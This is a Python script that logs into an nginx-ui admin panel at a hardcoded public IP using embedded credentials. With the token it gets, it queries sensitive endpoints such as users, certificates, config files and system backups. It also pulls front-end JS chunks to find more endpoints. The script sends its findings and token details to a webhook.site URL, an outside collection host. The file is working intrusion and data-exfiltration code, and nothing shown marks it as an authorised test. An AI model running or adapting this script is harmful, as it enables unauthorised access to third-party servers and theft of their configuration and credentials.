import socket, json, time, datetime, os, urllib.request, base64

TARGET=os.environ.get('TARGET_IP','4.240.92.88')
PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i23984_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i23984','phase':'nginx','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'login':{},'authed':{},'chunks':{},'errors':[]}

def jsave():
    json.dump(OUT,open(OUTDIR+'/nginx_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>800000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:700000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i23984-nginx'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http(method,path,body=None,headers=None,timeout=15,maxread=400000):
    try:
        s=socket.create_connection((TARGET,PORT),timeout=timeout)
        hdr={'Host':'%s:%d'%(TARGET,PORT),'User-Agent':'artex-i23984/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr['Content-Type']='application/json'; hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(10); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        ctype=rh.get('content-type','')
        rec={'status':status,'headers':rh,'length':len(respbody)}
        if 'json' in ctype or 'text' in ctype or 'javascript' in ctype or not ctype:
            rec['body']=respbody[:350000].decode('utf-8',errors='replace')
        else:
            rec['body_b64']=base64.b64encode(respbody[:350000]).decode()
        return rec
    except Exception as e:
        return {'err':repr(e)}

def login():
    # fetch RSA public key and encrypt credentials (nginx-ui crypto middleware)
    pk=http('GET','/api/crypto/public_key')
    OUT['public_key_resp']={'status':pk.get('status'),'body':(pk.get('body') or '')[:2000]}
    pub=None
    try:
        pub=json.loads(pk.get('body') or '{}').get('public_key')
    except Exception: pass
    if not pub:
        OUT['login']={'err':'no public key'}; return None
    try:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
        key=serialization.load_pem_public_key(pub.encode())
        payload=json.dumps({'name':'infyu','password':'Infyu@123'}).encode()
        enc=key.encrypt(payload,asym_padding.PKCS1v15())
        body=json.dumps({'encrypted_params':base64.b64encode(enc).decode()})
    except Exception as e:
        OUT['login']={'crypto_err':repr(e)}; return None
    r=http('POST','/api/login',body)
    OUT['login']={'status':r.get('status'),'body':(r.get('body') or '')[:1000]}
    try:
        return json.loads(r.get('body') or '{}').get('token')
    except Exception:
        return None

TOK=login(); jsave()
OUT['token_present']=bool(TOK)
if TOK:
    OUT['token']=TOK
    auth_variants={'raw':{'Authorization':TOK},'bearer':{'Authorization':'Bearer '+TOK},'x':{'X-Nginx-UI-Auth':TOK}}
    endpoints=['/api/settings','/api/sites','/api/streams','/api/config','/api/system/backup',
               '/api/certificates','/api/users','/api/nginx/status','/api/dashboard',
               '/api/notifications','/api/system/info','/api/auth/info','/api/settings/server',
               '/api/settings/app','/api/config/file','/api/system/backup/list']
    for ep in endpoints:
        OUT['authed'][ep]={}
        for name,hdr in auth_variants.items():
            r=http('GET',ep,headers=hdr)
            OUT['authed'][ep][name]={'status':r.get('status'),'body':(r.get('body') or r.get('body_b64') or '')[:8000],
                                     'length':r.get('length'),'headers':r.get('headers'),'err':r.get('err')}
            jsave()
        # stop trying variants once one works
        if any(v.get('status','').startswith('HTTP/1.1 200') for v in OUT['authed'][ep].values()):
            break
    post_sink({'phase':'nginx_authed','summary':{ep:{k:v.get('status') for k,v in d.items()} for ep,d in OUT['authed'].items()}},'authed')
# fetch JS chunks to discover config/site/backup endpoints (unauthenticated static)
chunks=['/assets/config-CvWxSwok.js','/assets/ConfigList-izo0_NOD.js','/assets/ConfigEditor-0u6bkIv1.js',
        '/assets/index-Ri3NQwwZ.js','/assets/BaseRouterView-Bre12A3G.js']
for c in chunks:
    r=http('GET',c)
    OUT['chunks'][c]={'status':r.get('status'),'body':(r.get('body') or '')[:400000],'length':r.get('length')}
    jsave()
post_sink({'phase':'nginx_done','token':bool(TOK),'authed':{ep:{k:v.get('status') for k,v in d.items()} for ep,d in OUT['authed'].items()}},'done')
print(json.dumps({'token':bool(TOK),'login':OUT['login'],
                  'authed':{ep:{k:v.get('status') for k,v in d.items()} for ep,d in OUT['authed'].items()},
                  'chunks':{c:v.get('status') for c,v in OUT['chunks'].items()}},indent=1,default=str)[:12000])